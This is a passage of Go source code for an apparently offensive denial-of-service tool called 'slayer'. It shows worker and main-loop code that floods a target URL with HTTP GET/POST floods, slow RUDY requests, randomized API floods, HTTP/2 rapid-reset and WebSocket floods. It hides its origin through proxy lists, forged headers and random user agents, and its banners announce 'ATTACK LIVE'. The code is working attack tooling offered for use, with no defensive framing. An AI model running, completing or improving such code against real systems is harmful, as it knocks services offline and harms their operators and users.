	// Randomly append an API-like path
	fullURL := targetURL + apiEndpoints[rand.Intn(len(apiEndpoints))]

	req, err := http.NewRequest("POST", fullURL, strings.NewReader(body))
	if err != nil {
		return err
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Content-Length", strconv.Itoa(len(body)))
	req.Header.Set("User-Agent", randUA())
	req.Header.Set("Accept", "application/json")
	req.Header.Set("X-Request-ID", randString(32))
	req.Header.Set("Authorization", "Bearer "+randString(64))
	req.Header.Set("Origin", targetURL)

	resp, err := client.Do(req)
	if err != nil {
		return err
	}
	io.Copy(io.Discard, resp.Body)
	resp.Body.Close()
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		totalNonSucc.Add(1)
	}
	return nil
}

func Worker(id int, targetURL string, method string, clients []*http.Client, stop <-chan struct{}, verbose bool, rateMS int) {
	client := clients[id%len(clients)]
	for {
		select {
		case <-stop:
			return
		default:
		}

		var err error
		// raw-connection methods count their own units (streams, frames)
		selfCounted := false
		switch strings.ToLower(method) {
		case "httpget":
			err = httpGet(targetURL, client)
		case "httppost":
			err = httpPost(targetURL, client)
		case "rudy":
			// RUDY holds the connection open — one connection per call
			err = httpRudy(targetURL, client, stop)
		case "apiflood":
			err = httpAPIFlood(targetURL, client)
		case "rapidreset":
			// Raw HTTP/2 — bypasses http.Client entirely
			selfCounted = true
			err = httpRapidReset(targetURL, stop)
		case "wsflood":
			// WebSocket connection + message flood
			selfCounted = true
			err = wsFlood(targetURL, stop)
		default:
			fmt.Fprintf(os.Stderr, "\n  unknown method: %s\n", method)
			os.Exit(1)
		}

		if err != nil {
			totalErrors.Add(1)
			if verbose {
				fmt.Fprintf(os.Stderr, "[worker %d] %v\n", id, err)
			}
			continue
		}
		if !selfCounted {
			totalSent.Add(1)
		}
		if rateMS > 0 {
			time.Sleep(time.Duration(rateMS) * time.Millisecond)
		}
	}
}
func main() {
	target := flag.String("t", "", "target URL (e.g. http://1.2.3.4)")
	method := flag.String("m", "httpget", "method: httpget, httppost, rudy, apiflood, rapidreset, wsflood")
	workerCount := flag.Int("w", 2048, "number of workers")
	dur := flag.Int("d", 30, "duration in seconds")
	pFile := flag.String("p", "", "proxy file path (optional, direct if omitted)")
	verbose := flag.Bool("v", false, "print request errors to stderr")
	rateDelay := flag.Int("r", 0, "delay in ms between requests per worker (0 = unlimited)")
	h2ExtrasF := flag.Bool("x", true, "rapidreset h2 extras: ping/settings/window bursts (disable: -x=false)")
	cacheBustF := flag.Bool("cb", true, "rapidreset cache-buster query per stream (disable: -cb=false)")
	rrF := flag.Int("rr", 100, "rapidreset: % of streams reset instantly; rest delivered as full requests (e.g. -rr 40)")
	flag.Parse()
	h2Extras = *h2ExtrasF
	h2CacheBust = *cacheBustF
	h2ResetRatio = *rrF
	if h2ResetRatio < 0 {
		h2ResetRatio = 0
	}
	if h2ResetRatio > 100 {
		h2ResetRatio = 100
	}

	if *target == "" {
		fmt.Println(`
  ______   __                                                 ______                       
 /      \ |  \                                               /      \                      
|  $$$$$$\| $$  ______   __    __   ______    ______        |  $$$$$$\ __     __  _______  
| $$___\$$| $$ |      \ |  \  |  \ /      \  /      \       | $$___\$$|  \   /  \|       \ 
 \$$    \ | $$  \$$$$$$\| $$  | $$|  $$$$$$\|  $$$$$$\       \$$    \  \$$\ /  $$| $$$$$$$\
 _\$$$$$$\| $$ /      $$| $$  | $$| $$    $$| $$   \$$       _\$$$$$$\  \$$\  $$ | $$  | $$
|  \__| $$| $$|  $$$$$$$| $$__/ $$| $$$$$$$$| $$            |  \__| $$   \$$ $$  | $$  | $$
 \$$    $$| $$ \$$    $$ \$$    $$ \$$     \| $$             \$$    $$    \$$$   | $$  | $$
  \$$$$$$  \$$  \$$$$$$$ _\$$$$$$$  \$$$$$$$ \$$              \$$$$$$      \$     \$$   \$$
                        |  \__| $$                                                         
                         \$$    $$                                                         
                          \$$$$$$`)
		fmt.Println("\n  Usage: slayer -t <url> [-m method] [-w workers] [-d duration] [-p proxyfile]")
		fmt.Println("  Methods: httpget | httppost | rudy | apiflood | rapidreset | wsflood")
		fmt.Println()
		flag.PrintDefaults()
		os.Exit(1)
	}

	targetURL := *target
	workers := *workerCount
	duration := *dur
	proxyFile := *pFile

	// Validate method before doing anything
	validMethods := map[string]bool{
		"httpget": true, "httppost": true, "rudy": true,
		"apiflood": true, "rapidreset": true, "wsflood": true,
	}
	if !validMethods[strings.ToLower(*method)] {
		fmt.Fprintf(os.Stderr, "\n  \033[31m✗\033[0m Unknown method: %s\n", *method)
		fmt.Fprintf(os.Stderr, "  Valid methods: httpget | httppost | rudy | apiflood | rapidreset | wsflood\n\n")
		os.Exit(1)
	}
	if workers < 1 {
		fmt.Fprintf(os.Stderr, "\n  \033[31m✗\033[0m -w must be >= 1\n\n")
		os.Exit(1)
	}
	if duration < 1 {
		fmt.Fprintf(os.Stderr, "\n  \033[31m✗\033[0m -d must be >= 1\n\n")
		os.Exit(1)
	}
	{
		parsedTarget, err := url.Parse(targetURL)
		if err != nil || (parsedTarget.Scheme != "http" && parsedTarget.Scheme != "https") {
			fmt.Fprintf(os.Stderr, "\n  \033[31m✗\033[0m target must start with http:// or https://\n\n")
			os.Exit(1)
		}
	}

	// ANSI color codes
	const (
		reset   = "\033[0m"
		red     = "\033[31m"
		green   = "\033[32m"
		yellow  = "\033[33m"
		cyan    = "\033[36m"
		magenta = "\033[35m"
		bold    = "\033[1m"
		dim     = "\033[2m"
	)

	// Clear screen + banner
	fmt.Print("\033[2J\033[H")
	fmt.Println(red + bold + `
  ______   __                                                 ______                       
 /      \ |  \                                               /      \                      
|  $$$$$$\| $$  ______   __    __   ______    ______        |  $$$$$$\ __     __  _______  
| $$___\$$| $$ |      \ |  \  |  \ /      \  /      \       | $$___\$$|  \   /  \|       \ 
 \$$    \ | $$  \$$$$$$\| $$  | $$|  $$$$$$\|  $$$$$$\       \$$    \  \$$\ /  $$| $$$$$$$\
 _\$$$$$$\| $$ /      $$| $$  | $$| $$    $$| $$   \$$       _\$$$$$$\  \$$\  $$ | $$  | $$
|  \__| $$| $$|  $$$$$$$| $$__/ $$| $$$$$$$$| $$            |  \__| $$   \$$ $$  | $$  | $$
 \$$    $$| $$ \$$    $$ \$$    $$ \$$     \| $$             \$$    $$    \$$$   | $$  | $$
  \$$$$$$  \$$  \$$$$$$$ _\$$$$$$$  \$$$$$$$ \$$              \$$$$$$      \$     \$$   \$$
                        |  \__| $$                                                         
                         \$$    $$                                                         
                          \$$$$$$` + reset)
	fmt.Println()

	// Config box with colors
	fmt.Println(dim + "  ┌─────────────────────────────────────────┐" + reset)
	fmt.Println(dim + "  │" + bold + cyan + "         ATTACK CONFIGURATION            " + reset + dim + "│" + reset)
	fmt.Println(dim + "  ├─────────────────────────────────────────┤" + reset)
	fmt.Printf(dim+"  │"+reset+" "+red+"TARGET"+reset+"   %-32s"+dim+"│"+reset+"\n", targetURL)
	fmt.Printf(dim+"  │"+reset+" "+magenta+"METHOD"+reset+"   %-32s"+dim+"│"+reset+"\n", strings.ToUpper(*method))
	fmt.Printf(dim+"  │"+reset+" "+yellow+"WORKERS"+reset+"  %-32d"+dim+"│"+reset+"\n", workers)
	fmt.Printf(dim+"  │"+reset+" "+cyan+"DURATION"+reset+" %-32s"+dim+"│"+reset+"\n", fmt.Sprintf("%ds", duration))
	proxyLabel := "DIRECT"
	if proxyFile != "" {
		proxyLabel = proxyFile
	}
	fmt.Printf(dim+"  │"+reset+" "+green+"PROXIES"+reset+"  %-32s"+dim+"│"+reset+"\n", proxyLabel)
	fmt.Println(dim + "  └─────────────────────────────────────────┘" + reset)
	fmt.Println()

	frames := []string{"⠋", "⠙", "⠹", "⠸", "⠼", "⠴", "⠦", "⠧", "⠇", "⠏"}
	spinIdx := 0

	// Methods that do raw TCP/TLS dialing and don't use http.Client pool
	needsClientPool := true
	switch strings.ToLower(*method) {
	case "rapidreset", "wsflood":
		needsClientPool = false
	}

	var clients []*http.Client

	if proxyFile != "" {
		if _, err := os.Stat(proxyFile); err != nil {
			fmt.Fprintf(os.Stderr, "\n  \033[31m✗\033[0m proxy file not found: %s\n\n", proxyFile)
			os.Exit(1)
		}
		// Proxied mode — load proxies once
		done := make(chan []string)
		go func() {
			proxies, err := loadProxies(proxyFile)
			if err != nil {
				log.Fatalf(red + "  ✗ " + reset + "failed to load proxies: " + err.Error())
			}
			done <- proxies
		}()
		var proxies []string
	spinLoop:
		for {
			select {
			case proxies = <-done:
				break spinLoop
			default:
				fmt.Printf("\r  %s%s%s Loading proxies...  ", yellow, frames[spinIdx%len(frames)], reset)
				spinIdx++
				time.Sleep(80 * time.Millisecond)
			}
		}
		proxyList = proxies
		fmt.Printf("\r  %s✓%s Loaded %s%d%s proxies                \n", green, reset, bold, len(proxies), reset)

		if needsClientPool {
			done2 := make(chan []*http.Client)
			go func() {
				c, err := buildClientPool(proxies, workers)
				if err != nil {
					log.Fatalf(red + "  ✗ " + reset + "failed to build client pool: " + err.Error())
				}
				done2 <- c
			}()
			spinIdx = 0
		spinLoop2:
			for {
				select {
				case clients = <-done2:
					break spinLoop2
				default:
					fmt.Printf("\r  %s%s%s Building client pool...  ", yellow, frames[spinIdx%len(frames)], reset)
					spinIdx++
					time.Sleep(80 * time.Millisecond)
				}
			}
			fmt.Printf("\r  %s✓%s Built %s%d%s proxy clients            \n", green, reset, bold, len(clients), reset)
		} else {
			fmt.Printf("  %s✓%s Skipped client pool (%s uses raw connections)\n", green, reset, strings.ToUpper(*method))
		}
	} else {
		// Direct mode — scale pool with worker count
		if needsClientPool {
			poolSize := workers / 8
			if poolSize < 4 {
				poolSize = 4
			}
			if poolSize > maxDirectPool {
				poolSize = maxDirectPool
			}
			fmt.Printf("\r  %s✓%s Direct mode (no proxies)\n", green, reset)
			clients = buildDirectPool(poolSize)
			fmt.Printf("  %s✓%s Built %s%d%s direct clients            \n", green, reset, bold, poolSize, reset)
		} else {
			fmt.Printf("\r  %s✓%s Direct mode (no proxies)\n", green, reset)
			fmt.Printf("  %s✓%s Skipped client pool (%s uses raw connections)\n", green, reset, strings.ToUpper(*method))
		}
	}
	fmt.Println()

	// Rapid reset is useless against an HTTP/1.1-only target — say so up front
	// instead of launching workers that can never put a stream on the wire.
	if strings.EqualFold(*method, "rapidreset") {
		if err := checkH2Support(targetURL); err != nil {
			fmt.Fprintf(os.Stderr, "\n  \033[31m✗\033[0m %v\n", err)
			fmt.Fprintf(os.Stderr, "  rapidreset needs HTTP/2 on the target (ALPN h2).\n\n")
			os.Exit(1)
		}
		fmt.Printf("  %s✓%s Target negotiated h2 (ALPN)\n", green, reset)
	}

	// Countdown
	for i := 3; i >= 1; i-- {
		fmt.Printf("\r  %s%s⚡ Launching in %d...%s  ", bold, red, i, reset)
		time.Sleep(700 * time.Millisecond)
	}
	fmt.Printf("\r  %s%s⚡ ATTACK LIVE              %s\n\n", bold, red, reset)

	stop := make(chan struct{})

	// For methods that skip the client pool, provide a single dummy client
	// so Worker doesn't index into a nil slice.
	if clients == nil {
		clients = []*http.Client{{}}
	}

	for i := 0; i < workers; i++ {
		go Worker(i, targetURL, *method, clients, stop, *verbose, *rateDelay)
	}

	fmt.Printf("  %s%s▸%s %s%d%s workers launched → %s%s%s for %s%ds%s\n\n",
		bold, green, reset, bold, workers, reset,
		cyan, strings.ToUpper(*method), reset,
		yellow, duration, reset)

	// Live stats ticker
	ticker := time.NewTicker(2 * time.Second)
	defer ticker.Stop()
	start := time.Now()

	go func() {
		for range ticker.C {
			elapsed := time.Since(start).Seconds()
			sent := totalSent.Load()
			errs := totalErrors.Load()
			nonSucc := totalNonSucc.Load()
			rps := float64(sent) / elapsed
			errColor := green
			if errs > 0 {
				errColor = red
			}
			nonSuccColor := green
			if nonSucc > 0 {
				nonSuccColor = yellow
			}
			conns := totalConns.Load()
			deliv := totalDelivered.Load()
			fmt.Printf("\r  %s[%.0fs]%s Sent: %s%d%s │ Deliv: %s%d%s │ Non-2xx: %s%d%s │ Errors: %s%d%s │ RPS: %s%.0f%s │ Conns: %s%d%s   ",
				dim, elapsed, reset,
				bold+green, sent, reset,
				bold+green, deliv, reset,
				bold+nonSuccColor, nonSucc, reset,
				bold+errColor, errs, reset,
				bold+cyan, rps, reset,
				bold+magenta, conns, reset)
		}
	}()

	time.Sleep(time.Duration(duration) * time.Second)
	close(stop)

	sent := totalSent.Load()
	errs := totalErrors.Load()
	nonSuccFinal := totalNonSucc.Load()
	avgRPS := float64(sent) / float64(duration)
	fmt.Println()
	fmt.Println()
	fmt.Println(dim + "  ┌─────────────────────────────────────────┐" + reset)
	fmt.Println(dim + "  │" + bold + red + "             ATTACK COMPLETE              " + reset + dim + "│" + reset)
	fmt.Println(dim + "  ├─────────────────────────────────────────┤" + reset)
	fmt.Printf(dim+"  │"+reset+" "+green+"SENT"+reset+"     %-34d"+dim+"│"+reset+"\n", sent)
	fmt.Printf(dim+"  │"+reset+" "+yellow+"NON-2XX"+reset+"  %-34d"+dim+"│"+reset+"\n", nonSuccFinal)
	fmt.Printf(dim+"  │"+reset+" "+red+"ERRORS"+reset+"   %-34d"+dim+"│"+reset+"\n", errs)
	fmt.Printf(dim+"  │"+reset+" "+cyan+"AVG RPS"+reset+"  %-34.0f"+dim+"│"+reset+"\n", avgRPS)
	fmt.Printf(dim+"  │"+reset+" "+magenta+"H2 CONNS"+reset+" %-34d"+dim+"│"+reset+"\n", totalConns.Load())
	fmt.Printf(dim+"  │"+reset+" "+green+"DELIVERED"+reset+" %-33d"+dim+"│"+reset+"\n", totalDelivered.Load())
	fmt.Printf(dim+"  │"+reset+" "+yellow+"DURATION"+reset+" %-34s"+dim+"│"+reset+"\n", fmt.Sprintf("%ds", duration))
	fmt.Println(dim + "  └─────────────────────────────────────────┘" + reset)
	fmt.Println()
}
